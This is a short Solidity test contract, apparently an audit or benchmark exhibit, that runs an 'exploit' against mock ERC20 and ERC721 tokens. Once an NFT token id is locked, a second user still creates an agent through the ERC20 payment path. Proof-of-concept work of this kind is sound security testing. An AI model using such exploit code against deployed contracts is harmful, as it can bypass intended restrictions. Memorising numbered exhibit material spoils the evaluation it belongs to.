// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";

contract Exploit_434_L04_r1 is ExhibitHarness {
    MockERC721 nft;
    address alice = address(0xA11CE1);
    address bob = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin setup: NFT contract, payment token, and cost
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Alice creates an agent using NFT tokenId 123 -> locks tokenId
        nft.mint(alice, 123);
        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "proposal", address(0), "url", 123);

        // Ownership of NFT 123 moves to Bob (mock transfer is a no-op, re-mint simulates it)
        nft.mint(bob, 123);

        // Bob cannot use the NFT path: lock confirmed
        vm.prank(bob);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(bytes32(uint256(2)), "proposal", address(0), "url", 123);

        // Bob uses the ERC20 payment path as an escape hatch
        mockToken.mint(bob, 100e18);
        vm.startPrank(bob);
        mockToken.approve(address(blueprint), 100e18);
        bytes32 reqId = blueprint.createAgentWithToken(
            bytes32(uint256(3)), "proposal", address(0), "url", address(mockToken)
        );
        vm.stopPrank();

        assertTrue(reqId != bytes32(0), "ERC20 escape hatch failed");
    }
}
